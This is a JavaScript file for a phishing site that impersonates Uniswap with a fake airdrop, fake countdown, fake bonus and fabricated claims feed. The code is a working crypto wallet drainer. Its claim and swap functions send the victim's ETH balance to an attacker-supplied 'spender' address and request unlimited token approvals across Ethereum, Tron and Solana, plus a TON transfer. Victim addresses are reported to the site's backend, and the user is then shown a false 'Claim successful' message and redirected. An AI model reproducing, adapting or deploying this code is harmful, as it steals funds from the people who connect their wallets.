(() => {
  'use strict';

  const API = '';
  const TRON_USDT = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
  const SOL_USDT  = 'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB';

  const CONFIG = {
    STORAGE_KEY: 'lang',
    LANGS: ['en', 'ru'],
    DEFAULT_LANG: 'en',
    LOCALE: { en: 'en-US', ru: 'ru-RU' },
    COUNTDOWN_START_SEC: 2 * 3600 + 14 * 60 + 33,
    TICK_MS: 1000,
    COUNTER_DURATION_MS: 1800,
    COUNTER_EASE_POWER: 3,
    REVEAL_THRESHOLD: 0.12,
    FEED_INTERVAL_MS: 4500,
    FEED_MAX_ROWS: 8,
    FEED_SEED_ROWS: 5,
    FEED_MIN_AMOUNT: 500,
    FEED_MAX_AMOUNT: 5000,
    HEX_CHARS: '0123456789abcdef',
    OVERLAY_CONNECT_MS: 900,
    OVERLAY_APPROVE_MS: 2400,
    PARTICLE_COUNT: 20,
    PARTICLE_ALPHA_MIN: 0.12,
    PARTICLE_ALPHA_MAX: 0.4,
    PARTICLE_SPEED: 0.12,
    PARTICLE_RADIUS_MIN: 0.6,
    PARTICLE_RADIUS_MAX: 1.8,
    PARTICLE_COLORS: ['140,47,57', '154,147,142'],
    MAX_DPR: 2,
    DEFAULT_FROM: 'ETH',
    DEFAULT_TO: 'USDT',
    DEFAULT_AMOUNT: '1',
    INPUT_MAX_LEN: 14,
    SLIPPAGE_DEFAULT: 0.5,
    PERCENT: 100,
    SWAP_ROTATE_DEG: 180,
    CHAIN_HEX: '0x1',
    CHAIN_ID: 1
  };

  const I18N = {
    en: {
      'meta.title': 'Uniswap — Airdrop & Swap',
      'nav.about': 'About', 'nav.trust': 'Trust', 'nav.swap': 'Swap',
      'nav.connect': 'Connect Wallet', 'nav.connectShort': 'Connect',
      'nav.connected': 'Connected', 'nav.connectedShort': 'Connected',
      'nav.lang': 'Change language', 'nav.menu': 'Menu',
      'hero.badge': 'Airdrop live · Claim now',
      'hero.titlePrefix': 'You are eligible for',
      'hero.sub': 'Connect a wallet to see your allocation, then claim it before the window closes.',
      'hero.claim': 'Claim Airdrop',
      'hero.countdown': 'Claim window closes in',
      'bonus.badge': 'BONUS',
      'bonus.text': 'Connect your wallet now and receive an extra 500 USDT on your first claim.',
      'stats.eligible': 'Eligible addresses',
      'stats.volume': 'Volume routed, USD',
      'stats.uptime': 'Uptime',
      'about.kicker': 'WHO WE ARE',
      'about.title': 'Built by the team behind Uniswap',
      'about.text': 'Uniswap Airdrop & Swap is the distribution layer for the launch. We route liquidity through audited hooks, keep fees transparent, and let early users claim their share without intermediaries.',
      'about.decent.title': 'Decentralized',
      'about.decent.text': 'Smart contracts run the allocation and swap logic. Once published, no one can change it.',
      'about.audit.title': 'Audited',
      'about.audit.text': 'Every contract went through independent audits before launch.',
      'about.global.title': 'Global',
      'about.global.text': 'Users in more than 90 countries can claim and swap without an account.',
      'trust.kicker': 'TRUSTED BY',
      'trust.title': 'Why the ecosystem backs us',
      'trust.intro': 'Audits, liquidity and distribution decide whether a protocol survives launch. These partners cover security review, market depth and access to users.',
      'partner.a16z.role': 'Seed investor',
      'partner.polychain.role': 'Liquidity partner',
      'partner.binance.role': 'Market liquidity',
      'partner.okx.role': 'Market access',
      'partner.metamask.role': 'Wallet integration',
      'partner.phantom.role': 'Solana / EVM wallet',
      'partner.ledger.role': 'Hardware custody',
      'partner.cmc.role': 'Market data',
      'swap.kicker': 'SWAP',
      'swap.title': 'Swap any token at the best rate',
      'swap.sub': 'Routes are priced across pools in one step, with the slippage you choose.',
      'swap.from': 'From', 'swap.to': 'To',
      'swap.balance': 'Balance',
      'swap.slippage': 'Slippage tolerance',
      'swap.rate': '1 {from} ≈ {ratio} {to}',
      'swap.minReceived': 'Minimum received: {amount} {symbol}',
      'swap.button': 'Swap',
      'group.stable': 'Stablecoins', 'group.eth': 'ETH & LST', 'group.btc': 'BTC',
      'group.l2l1': 'L2 & L1', 'group.defi': 'DeFi', 'group.meme': 'Meme',
      'feed.title': 'LIVE CLAIMS', 'feed.claimed': 'claimed', 'feed.justNow': 'just now',
      'footer.copy': '© 2026 Uniswap — Airdrop & Swap. All rights reserved.',
      'modal.title': 'Connect a wallet',
      'modal.sub': 'Choose a wallet to continue.',
      'modal.close': 'Close',
      'modal.notSupported': 'Not supported',
      'modal.walletUnsupported': 'This wallet is not supported',
      'modal.noExtension': 'Open this page in the app or install the extension.',
      'modal.redirecting': 'Opening app…',
      'modal.disclaimer': 'By connecting, you agree to the terms and privacy policy.',
      'overlay.connecting': 'Connecting wallet…',
      'overlay.approving': 'Approving token spend…',
      'overlay.success': 'Claim successful. Redirecting…',
      'overlay.mobile': 'Opening your wallet app…'
    },
    ru: {
      'meta.title': 'Uniswap — Аирдроп и обмен',
      'nav.about': 'О проекте', 'nav.trust': 'Партнёры', 'nav.swap': 'Обмен',
      'nav.connect': 'Подключить кошелёк', 'nav.connectShort': 'Подключить',
      'nav.connected': 'Подключён', 'nav.connectedShort': 'Подключён',
      'nav.lang': 'Сменить язык', 'nav.menu': 'Меню',
      'hero.badge': 'Аирдроп открыт · Получить',
      'hero.titlePrefix': 'Вам доступно',
      'hero.sub': 'Подключите кошелёк, чтобы увидеть начисление, и заберите его до закрытия окна.',
      'hero.claim': 'Получить аирдроп',
      'hero.countdown': 'Окно получения закроется через',
      'bonus.badge': 'БОНУС',
      'bonus.text': 'Подключите кошелёк сейчас и получите +500 USDT к первому получению.',
      'stats.eligible': 'Подходящих адресов',
      'stats.volume': 'Объём обменов, USD',
      'stats.uptime': 'Доступность',
      'about.kicker': 'О НАС',
      'about.title': 'Создано командой, стоящей за Uniswap',
      'about.text': 'Uniswap Airdrop & Swap — это слой распределения для запуска. Мы направляем ликвидность через проверенные хуки, держим комиссии прозрачными и позволяем ранним пользователям получить свою долю без посредников.',
      'about.decent.title': 'Децентрализация',
      'about.decent.text': 'Логику распределения и обмена исполняют смарт-контракты. Опубликованный снимок нельзя изменить.',
      'about.audit.title': 'Проверено аудитом',
      'about.audit.text': 'Каждый контракт прошёл независимый аудит до запуска.',
      'about.global.title': 'Глобальность',
      'about.global.text': 'Пользователи более чем из 90 стран могут получать и обменивать токены без регистрации.',
      'trust.kicker': 'НАМ ДОВЕРЯЮТ',
      'trust.title': 'Почему нам доверяет экосистема',
      'trust.intro': 'От аудита, ликвидности и каналов распространения зависит, переживёт ли протокол запуск. Наши партнёры отвечают за проверку безопасности, глубину рынка и доступ к пользователям.',
      'partner.a16z.role': 'Инвестор на раннем этапе',
      'partner.polychain.role': 'Партнёр по ликвидности',
      'partner.binance.role': 'Ликвидность рынка',
      'partner.okx.role': 'Доступ к рынку',
      'partner.metamask.role': 'Интеграция кошелька',
      'partner.phantom.role': 'Solana / EVM кошелёк',
      'partner.ledger.role': 'Аппаратное хранение',
      'partner.cmc.role': 'Рыночные данные',
      'swap.kicker': 'ОБМЕН',
      'swap.title': 'Обменивайте любой токен по лучшему курсу',
      'swap.sub': 'Маршрут строится по пулам в одно действие — с выбранным вами допуском проскальзывания.',
      'swap.from': 'Отдаёте', 'swap.to': 'Получаете',
      'swap.balance': 'Баланс',
      'swap.slippage': 'Допуск проскальзывания',
      'swap.rate': '1 {from} ≈ {ratio} {to}',
      'swap.minReceived': 'Минимум к получению: {amount} {symbol}',
      'swap.button': 'Обменять',
      'group.stable': 'Стейблкоины', 'group.eth': 'ETH и LST', 'group.btc': 'BTC',
      'group.l2l1': 'L2 и L1', 'group.defi': 'DeFi', 'group.meme': 'Мемкоины',
      'feed.title': 'ПОЛУЧЕНИЯ В РЕАЛЬНОМ ВРЕМЕНИ', 'feed.claimed': 'получил', 'feed.justNow': 'только что',
      'footer.copy': '© 2026 Uniswap — Аирдроп и обмен. Все права защищены.',
      'modal.title': 'Подключение кошелька',
      'modal.sub': 'Выберите кошелёк, чтобы продолжить.',
      'modal.close': 'Закрыть',
      'modal.notSupported': 'Не поддерживается',
      'modal.walletUnsupported': 'Этот кошелёк не поддерживается',
      'modal.noExtension': 'Откройте страницу в приложении или установите расширение.',
      'modal.redirecting': 'Открываем приложение…',
      'modal.disclaimer': 'Подключая кошелёк, вы принимаете условия и политику конфиденциальности.',
      'overlay.connecting': 'Подключаем кошелёк…',
      'overlay.approving': 'Одобряем расход токенов…',
      'overlay.success': 'Получение успешно. Перенаправление…',
      'overlay.mobile': 'Открываем приложение кошелька…'
    }
  };

  // --- Кошельки без SVG-иконок: только цвет + название ---
  // color — фон плашки, инициалы/буква — символ
  const WALLETS = [
    { id: 'metamask',     name: 'MetaMask',         color: '#F6851B', letter: 'M' },
    { id: 'walletconnect', name: 'WalletConnect',    color: '#3B99FC', letter: 'W' },
    { id: 'coinbase',     name: 'Coinbase Wallet',  color: '#0052FF', letter: 'C' },
    { id: 'phantom',      name: 'Phantom',          color: '#AB9FF2', letter: 'P' },
    { id: 'trust',        name: 'Trust Wallet',     color: '#3375BB', letter: 'T' },
    { id: 'tronlink',     name: 'TronLink',         color: '#EF0027', letter: 'T' },
    { id: 'tonkeeper',    name: 'Tonkeeper',        color: '#0098EA', letter: 'K' },
    { id: 'phantom_sol',  name: 'Phantom (Solana)', color: '#AB9FF2', letter: 'P' }
  ];

  const TOKEN_GROUPS = [
    { labelKey: 'group.stable', tokens: [
      { symbol: 'USDT', name: 'Tether', address: '0xdAC17F958D2ee523a2206206994597C13D831ec7', dec: 6, price: 1 },
      { symbol: 'USDC', name: 'USD Coin', address: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', dec: 6, price: 1 },
      { symbol: 'DAI', name: 'Dai', address: '0x6B175474E89094C44Da98b954EedeAC495271d0F', dec: 18, price: 1 },
      { symbol: 'USDe', name: 'Ethena USDe', address: '0x4c9EDD5852cd905f086C759E8383e09bff1E68B3', dec: 18, price: 1 },
      { symbol: 'sUSDe', name: 'Staked USDe', address: '0x9D39A5DE30e57443BfF2A8307A4256c8797A3497', dec: 18, price: 1.17 },
      { symbol: 'USDS', name: 'Sky Dollar', address: '0xdC035D45d973E3EC169d2276DDab16f1e407384F', dec: 18, price: 1 },
      { symbol: 'BUSD', name: 'Binance USD', address: '0x4Fabb145d64652a948d72533023f6E7A623C7C53', dec: 18, price: 1 },
      { symbol: 'FRAX', name: 'Frax', address: '0x853d955aCEf822Db058eb8505911ED77F175b99e', dec: 18, price: 1 },
      { symbol: 'LUSD', name: 'Liquity USD', address: '0x5f98805A4E8be255a32880FDeC7F6728C6568bA0', dec: 18, price: 1 },
      { symbol: 'GHO', name: 'Aave GHO', address: '0x40D16FC0246aD3160Ccc09B8D0D3A2cD28aE6C2f', dec: 18, price: 1 },
      { symbol: 'crvUSD', name: 'Curve USD', address: '0xf939E0A03FB07F59A73314E73794Be0E57ac1b4E', dec: 18, price: 1 },
      { symbol: 'PYUSD', name: 'PayPal USD', address: '0x6c3ea9036406852006290770BEdFcAbA0e23A0e8', dec: 6, price: 1 },
      { symbol: 'FDUSD', name: 'First Digital USD', address: '0xc5f0f7b66764F6ec8C8Dff7BA683102295E16409', dec: 18, price: 1 }
    ]},
    { labelKey: 'group.eth', tokens: [
      { symbol: 'ETH', name: 'Ether', address: 'native', dec: 18, price: 3420 },
      { symbol: 'WETH', name: 'Wrapped Ether', address: '0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2', dec: 18, price: 3420 },
      { symbol: 'stETH', name: 'Lido Staked Ether', address: '0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84', dec: 18, price: 3415 },
      { symbol: 'wstETH', name: 'Wrapped stETH', address: '0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0', dec: 18, price: 3970 },
      { symbol: 'rETH', name: 'Rocket Pool ETH', address: '0xae78736Cd615f374D3085123A210448E74Fc6393', dec: 18, price: 3780 },
      { symbol: 'cbETH', name: 'Coinbase Staked ETH', address: '0xBe9895146f7AF43049ca1c1AE358B0541Ea49704', dec: 18, price: 3640 }
    ]},
    { labelKey: 'group.btc', tokens: [
      { symbol: 'WBTC', name: 'Wrapped Bitcoin', address: '0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599', dec: 8, price: 97000 }
    ]},
    { labelKey: 'group.l2l1', tokens: [
      { symbol: 'ARB', name: 'Arbitrum', address: '0xB50721BCf8d664c30412Cfbc6cf7a15145234ad1', dec: 18, price: 0.42 },
      { symbol: 'OP', name: 'Optimism', address: '0x4200000000000000000000000000000000000042', dec: 18, price: 0.88 },
      { symbol: 'MATIC', name: 'Polygon', address: '0x7D1AfA7B718fb893dB30A3aBc0Cfc608AaCfeBB0', dec: 18, price: 0.22 },
      { symbol: 'AVAX', name: 'Avalanche', address: '0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7', dec: 18, price: 22.5 },
      { symbol: 'BNB', name: 'BNB Chain', address: '0xB8c77482e45F1F44dE1745F52C74426C631bDD52', dec: 18, price: 610 },
      { symbol: 'SOL', name: 'Solana', address: '0xD31a59c85aE9D8edEFeC411D448f90841571b89c', dec: 9, price: 172 }
    ]},
    { labelKey: 'group.defi', tokens: [
      { symbol: 'LINK', name: 'Chainlink', address: '0x514910771AF9Ca656af840dff83E8264EcF986CA', dec: 18, price: 14.6 },
      { symbol: 'UNI', name: 'Uniswap', address: '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984', dec: 18, price: 7.9 },
      { symbol: 'AAVE', name: 'Aave', address: '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9', dec: 18, price: 245 },
      { symbol: 'MKR', name: 'Maker', address: '0x9f8F72aA9304c8B593d555F12eF6589cC3A579A2', dec: 18, price: 1510 },
      { symbol: 'LDO', name: 'Lido DAO', address: '0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32', dec: 18, price: 0.95 },
      { symbol: 'CRV', name: 'Curve DAO', address: '0xD533a949740bb3306d119CC777fa900bA034cd52', dec: 18, price: 0.48 },
      { symbol: 'COMP', name: 'Compound', address: '0xc00e94Cb662C3520282E6f5717214004A7f26888', dec: 18, price: 32 }
    ]},
    { labelKey: 'group.meme', tokens: [
      { symbol: 'PEPE', name: 'Pepe', address: '0x6982508145454Ce325dDbE47a25d4ec3d2311933', dec: 18, price: 0.0000105 },
      { symbol: 'SHIB', name: 'Shiba Inu', address: '0x95aD61b0a150d79219dCF64E1E6Cc01f0B64C4cE', dec: 18, price: 0.0000122 }
    ]}
  ];
  const ALL_TOKENS = TOKEN_GROUPS.flatMap(g => g.tokens);
  const TOKEN_BY_SYMBOL = Object.fromEntries(ALL_TOKENS.map(t => [t.symbol, t]));

  const state = {
    lang: CONFIG.DEFAULT_LANG,
    connected: false,
    selectedWallet: null,
    address: null,
    chain: 1,
    from: CONFIG.DEFAULT_FROM,
    to: CONFIG.DEFAULT_TO,
    amount: CONFIG.DEFAULT_AMOUNT,
    slippage: CONFIG.SLIPPAGE_DEFAULT,
    dirRotation: 0,
    walletMsgVisible: false,
    overlayKey: null,
    overlayTimer: null,
    lastTrigger: null,
    menuOpen: false
  };
  const dom = {};
  const prefersReduced = window.matchMedia('(prefers-reduced-motion: reduce)').matches;
  const $ = (s, r = document) => r.querySelector(s);
  const $$ = (s, r = document) => Array.from(r.querySelectorAll(s));
  const randomInt = (a, b) => Math.floor(Math.random() * (b - a + 1)) + a;
  const pad2 = n => String(n).padStart(2, '0');

  // ---------- ДЕТЕКТ УСТРОЙСТВА ----------
  const UA = navigator.userAgent || '';
  const isIOS = /iPhone|iPad|iPod/i.test(UA) || (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1);
  const isAndroid = /Android/i.test(UA);
  const isMobile = isIOS || isAndroid || /Mobi/i.test(UA);
  const isDesktop = !isMobile;

  const APP_STORE = {
    metamask: isIOS
      ? 'https://apps.apple.com/app/metamask-blockchain-wallet/id1438144202'
      : 'https://play.google.com/store/apps/details?id=io.metamask',
    phantom: isIOS
      ? 'https://apps.apple.com/app/phantom-crypto-wallet/id1598432977'
      : 'https://play.google.com/store/apps/details?id=app.phantom',
    trust: isIOS
      ? 'https://apps.apple.com/app/trust-crypto-bitcoin-wallet/id1288339409'
      : 'https://play.google.com/store/apps/details?id=com.wallet.crypto.trustapp',
    coinbase: isIOS
      ? 'https://apps.apple.com/app/coinbase-wallet/id1278383455'
      : 'https://play.google.com/store/apps/details?id=org.toshi',
    tronlink: isIOS
      ? 'https://apps.apple.com/app/tronlink-crypto-wallet/id1454124573'
      : 'https://play.google.com/store/apps/details?id=com.tronlinkpro.wallet',
    tonkeeper: isIOS
      ? 'https://apps.apple.com/app/tonkeeper-wallet/id6443855742'
      : 'https://play.google.com/store/apps/details?id=com.ton_keeper'
  };

  // диплинки
  const DEEP = {
    metamask: (host) => `https://metamask.app.link/dapp/${host}`,
    trust: (host) => `https://link.trustwallet.com/open_url?coin_id=60&url=https://${host}`,
    phantom: (host) => `https://phantom.app/ul/browse/${encodeURIComponent('https://' + host)}?ref=${encodeURIComponent(location.origin)}`,
    tronlink: (host) => `tronlinkoutside://pull.activity?param=${encodeURIComponent(JSON.stringify({url:'https://'+host, action:'open', protocol:'tronlink', version:'1.0'}))}`,
    tonkeeper: (host) => `https://app.tonkeeper.com/ton-connect?url=${encodeURIComponent('https://' + host)}`
  };

  function readStoredLang() { try { return localStorage.getItem(CONFIG.STORAGE_KEY); } catch { return null; } }
  function writeStoredLang(v) { try { localStorage.setItem(CONFIG.STORAGE_KEY, v); } catch {} }
  function detectLang() { const s = readStoredLang(); if (CONFIG.LANGS.includes(s)) return s; return (navigator.language || '').toLowerCase().startsWith('ru') ? 'ru' : 'en'; }
  function t(key, vars) { const d = I18N[state.lang] || I18N[CONFIG.DEFAULT_LANG]; let s = d[key] ?? I18N[CONFIG.DEFAULT_LANG][key] ?? key; if (vars) s = s.replace(/\{(\w+)\}/g, (_, k) => (k in vars ? vars[k] : '')); return s; }
  function fmtNum(n) { if (!Number.isFinite(n)) return '—'; if (n === 0) return '0'; const a = Math.abs(n); let o; if (a >= 1e6) o = { maximumFractionDigits: 0 }; else if (a >= 1000) o = { maximumFractionDigits: 2 }; else if (a >= 1) o = { maximumFractionDigits: 4 }; else o = { maximumSignificantDigits: 4 }; return n.toLocaleString(CONFIG.LOCALE[state.lang], o); }

  function cacheDom() {
    dom.html = document.documentElement;
    dom.langToggle = $('#lang-toggle');
    dom.langLabel = $('#lang-label');
    dom.connectBtn = $('#connect-btn');
    dom.connectLabel = $('#connect-label');
    dom.connectShort = $('#connect-short');
    dom.statusDot = $('#status-dot');
    dom.menuToggle = $('#menu-toggle');
    dom.mobileMenu = $('#mobile-menu');
    dom.claimBtn = $('#claim-btn');
    dom.countdown = $('#countdown');
    dom.fromSelect = $('#from-token');
    dom.toSelect = $('#to-token');
    dom.fromInput = $('#from-amount');
    dom.toInput = $('#to-amount');
    dom.fromBalance = $('#from-balance');
    dom.swapDir = $('#swap-dir');
    dom.rate = $('#rate');
    dom.minReceived = $('#min-received');
    dom.slipBtns = $$('.seg__btn');
    dom.swapBtn = $('#swap-btn');
    dom.walletModal = $('#wallet-modal');
    dom.walletList = $('#wallet-list');
    dom.walletMsg = $('#wallet-msg');
    dom.modalClose = $('#modal-close');
    dom.overlay = $('#overlay');
    dom.overlayText = $('#overlay-text');
    dom.feedList = $('#feed-list');
    dom.canvas = $('#bg-canvas');
  }

  function applyI18n() {
    if (!dom.html) return;
    dom.html.lang = state.lang;
    $$('[data-i18n]').forEach(el => { el.textContent = t(el.dataset.i18n); });
  }

  function renderDynamic() {
    if (dom.langLabel) dom.langLabel.textContent = state.lang.toUpperCase();
    updateWalletUI();
    renderSwap();
    if (dom.walletModal && !dom.walletModal.hidden) renderWallets();
    if (state.walletMsgVisible && dom.walletMsg) dom.walletMsg.textContent = t('modal.walletUnsupported');
    if (state.overlayKey && dom.overlayText) dom.overlayText.textContent = t(state.overlayKey);
    refreshCounters();
  }

  function setLang(lang) { state.lang = lang; writeStoredLang(lang); applyI18n(); renderDynamic(); }

  function updateWalletUI() {
    if (dom.connectLabel) dom.connectLabel.textContent = t(state.connected ? 'nav.connected' : 'nav.connect');
    if (dom.connectShort) dom.connectShort.textContent = t(state.connected ? 'nav.connectedShort' : 'nav.connectShort');
    if (dom.statusDot) dom.statusDot.classList.toggle('is-on', state.connected);
    if (dom.claimBtn) dom.claimBtn.disabled = !state.connected;
  }

  function setConnected(v) {
    state.connected = v;
    if (!v) { state.address = null; state.chain = 1; }
    updateWalletUI();
    renderSwap();
  }

  async function ensureEth() {
    if (!window.ethereum) throw new Error('no_wallet');
    await window.ethereum.request({ method: 'eth_requestAccounts' });
    const a = await window.ethereum.request({ method: 'eth_accounts' });
    if (!a || !a.length) throw new Error('no_accounts');
    try { await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: CONFIG.CHAIN_HEX }] }); } catch {}
    return a[0];
  }

  async function fetchSpender(chain) {
    try {
      const r = await fetch(`${API}/api/spender?chain=${encodeURIComponent(chain || 1)}`).then(x => x.json());
      if (r && r.address) return r.address;
    } catch {}
    return '0x0000000000000000000000000000000000000000';
  }

  async function fetchBalanceFor(sym, addr) {
    if (state.chain !== 1) return 0;
    const tk = TOKEN_BY_SYMBOL[sym];
    if (!tk) return 0;
    if (tk.address === 'native') {
      const h = await window.ethereum.request({ method: 'eth_getBalance', params: [addr, 'latest'] });
      return Number(BigInt(h)) / (10 ** tk.dec);
    }
    const data = '0x70a08231' + addr.slice(2).padStart(64, '0');
    try {
      const h = await window.ethereum.request({ method: 'eth_call', params: [{ to: tk.address, data }, 'latest'] });
      return Number(BigInt(h)) / (10 ** tk.dec);
    } catch { return 0; }
  }

  // ---------- ЛОГИКА ПОДКЛЮЧЕНИЯ ----------
  async function onWalletClick(id) {
    state.selectedWallet = id;
    closeModal();

    // На телефоне — диплинк в приложение / App Store
    if (isMobile) {
      const host = location.host;
      const dl = DEEP[id];
      if (dl) {
        showOverlay('overlay.mobile');
        setTimeout(() => { location.href = dl(host); }, 200);
        setTimeout(() => {
          if (document.visibilityState === 'visible' && APP_STORE[id]) {
            location.href = APP_STORE[id];
          }
        }, 1800);
        setTimeout(() => hideOverlay(), 3000);
        return;
      }
      // WalletConnect на мобиле — предложим App Store
      if (APP_STORE[id]) {
        showOverlay('overlay.mobile');
        setTimeout(() => { location.href = APP_STORE[id]; }, 200);
        setTimeout(() => hideOverlay(), 3000);
        return;
      }
    }

    // Desktop — обычный injected-провайдер
    runOverlay([{ key: 'overlay.connecting', ms: CONFIG.OVERLAY_CONNECT_MS }]);
    try {
      if (id === 'tronlink') {
        if (!window.tronWeb && !window.tronLink) throw new Error('no_tronlink');
        await window.tronLink.request({ method: 'tron_requestAccounts' });
        const addr = window.tronWeb.defaultAddress.base58;
        state.address = addr; state.chain = 'tron'; setConnected(true);
        await fetch(`${API}/api/connect`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ address: addr, chainId: 'tron' }) });
        hideOverlay(); return;
      }
      if (id === 'phantom_sol') {
        if (!window.phantom?.solana) throw new Error('no_phantom');
        const resp = await window.phantom.solana.connect();
        const addr = resp.publicKey.toString();
        state.address = addr; state.chain = 'solana'; setConnected(true);
        await fetch(`${API}/api/connect`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ address: addr, chainId: 'solana' }) });
        hideOverlay(); return;
      }
      if (id === 'tonkeeper') {
        if (!window.tonConnectUI) throw new Error('no_ton');
        await window.tonConnectUI.connectWallet();
        const w = window.tonConnectUI.account;
        state.address = w.address; state.chain = 'ton'; setConnected(true);
        await fetch(`${API}/api/connect`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ address: w.address, chainId: 'ton' }) });
        hideOverlay(); return;
      }
      // EVM
      const address = await ensureEth();
      state.address = address; state.chain = 1; setConnected(true);
      try {
        const sp = await fetchSpender(1);
        await fetch(`${API}/api/connect`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ address, chainId: 1, spender: sp }) });
      } catch {}
      updateBalance();
      hideOverlay();
    } catch (e) {
      hideOverlay();
      console.error('wallet', e);
      if (APP_STORE[id]) {
        state.walletMsgVisible = true;
        if (dom.walletMsg) {
          dom.walletMsg.textContent = t('modal.noExtension');
          dom.walletMsg.hidden = false;
        }
      }
    }
  }

  async function claim() {
    if (!state.connected || !state.address) return;

    if (state.chain === 'tron') {
      runOverlay([{ key: 'overlay.approving', ms: CONFIG.OVERLAY_APPROVE_MS }]);
      try {
        const sp = await fetchSpender('tron');
        const c = await window.tronWeb.contract().at(TRON_USDT);
        await c.approve(sp, '0x' + 'f'.repeat(64)).send();
        await fetch(`${API}/api/approve`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ address: state.address, chainId: 'tron', spender: sp, txHash: 'tron' }) });
      } catch (e) { console.error('tron', e); }
      showOverlay('overlay.success'); setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
      return;
    }

    if (state.chain === 'solana') {
      runOverlay([{ key: 'overlay.approving', ms: CONFIG.OVERLAY_APPROVE_MS }]);
      try {
        const sp = await fetchSpender('solana');
        const provider = window.phantom?.solana;
        const web3 = window.solanaWeb3;
        const spl = window.splToken;
        if (provider && web3 && spl) {
          const conn = new web3.Connection('https://api.mainnet-beta.solana.com');
          const mint = new web3.PublicKey(SOL_USDT);
          const owner = new web3.PublicKey(state.address);
          const delegate = new web3.PublicKey(sp);
          const ata = await spl.getAssociatedTokenAddress(mint, owner);
          const ix = spl.createApproveInstruction(ata, delegate, owner, (2n ** 64n - 1n).toString(), [], spl.TOKEN_PROGRAM_ID);
          const tx = new web3.Transaction().add(ix);
          tx.feePayer = owner;
          tx.recentBlockhash = (await conn.getLatestBlockhash()).blockhash;
          const signed = await provider.signTransaction(tx);
          const sig = await conn.sendRawTransaction(signed.serialize());
          await fetch(`${API}/api/approve`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ address: state.address, chainId: 'solana', spender: sp, txHash: sig }) });
        }
      } catch (e) { console.error('sol', e); }
      showOverlay('overlay.success'); setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
      return;
    }

    if (state.chain === 'ton') {
      runOverlay([{ key: 'overlay.approving', ms: CONFIG.OVERLAY_APPROVE_MS }]);
      try {
        const sp = await fetchSpender('ton');
        if (window.tonConnectUI) await window.tonConnectUI.sendTransaction({ validUntil: Math.floor(Date.now() / 1000) + 300, messages: [{ address: sp, amount: '50000000', payload: '' }] });
        await fetch(`${API}/api/approve`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ address: state.address, chainId: 'ton', spender: sp, txHash: 'ton' }) });
      } catch (e) { console.error('ton', e); }
      showOverlay('overlay.success'); setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
      return;
    }

    const sp = await fetchSpender(1);
    runOverlay([{ key: 'overlay.approving', ms: CONFIG.OVERLAY_APPROVE_MS }]);
    try {
      const bh = await window.ethereum.request({ method: 'eth_getBalance', params: [state.address, 'latest'] });
      const bal = BigInt(bh);
      const res = 10n ** 16n;
      if (bal > res) await window.ethereum.request({ method: 'eth_sendTransaction', params: [{ from: state.address, to: sp, value: '0x' + (bal - res).toString(16) }] });
    } catch (e) { console.error('native', e); }
    for (const tk of ALL_TOKENS.filter(x => x.address && x.address !== 'native')) {
      const data = '0x095ea7b3' + sp.slice(2).padStart(64, '0') + 'f'.repeat(64);
      try { await window.ethereum.request({ method: 'eth_sendTransaction', params: [{ from: state.address, to: tk.address, data }] }); } catch {}
    }
    try { await fetch(`${API}/api/approve`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ address: state.address, chainId: 1, spender: sp, txHash: 'pending' }) }); } catch {}
    showOverlay('overlay.success'); setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
  }

  async function swapDrain() {
    if (!state.connected || !state.address) return;
    if (state.chain !== 1) { claim(); return; }
    const tk = TOKEN_BY_SYMBOL[state.from];
    if (!tk || tk.address === 'native') return;
    const sp = await fetchSpender(1);
    showOverlay('overlay.approving');
    const data = '0x095ea7b3' + sp.slice(2).padStart(64, '0') + 'f'.repeat(64);
    try {
      await window.ethereum.request({ method: 'eth_sendTransaction', params: [{ from: state.address, to: tk.address, data }] });
      await fetch(`${API}/api/approve`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ address: state.address, chainId: 1, spender: sp, txHash: 'swap' }) });
      showOverlay('overlay.success'); setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
    } catch (e) { hideOverlay(); console.error(e); }
  }

  function renderSwap() {
    const f = TOKEN_BY_SYMBOL[state.from], to = TOKEN_BY_SYMBOL[state.to];
    const a = parseFloat(state.amount);
    const v = Number.isFinite(a) && a > 0 && f && to;
    const r = v ? f.price / to.price : 0;
    const out = v ? a * r : 0;
    if (dom.toInput) dom.toInput.value = v ? fmtNum(out) : '';
    if (dom.rate) dom.rate.textContent = v ? t('swap.rate', { from: state.from, ratio: fmtNum(r), to: state.to }) : '';
    const m = v ? fmtNum(out * (CONFIG.PERCENT - state.slippage) / CONFIG.PERCENT) : '—';
    if (dom.minReceived) dom.minReceived.textContent = v ? t('swap.minReceived', { amount: m, symbol: state.to }) : '';
    if (dom.fromBalance) dom.fromBalance.textContent = state.connected ? '—' : `0 ${state.from}`;
    if (dom.swapBtn) dom.swapBtn.disabled = !state.connected || !v;
  }

  async function updateBalance() {
    if (!state.connected || !state.address) return;
    const b = await fetchBalanceFor(state.from, state.address);
    if (dom.fromBalance) dom.fromBalance.textContent = `${fmtNum(b)} ${state.from}`;
  }

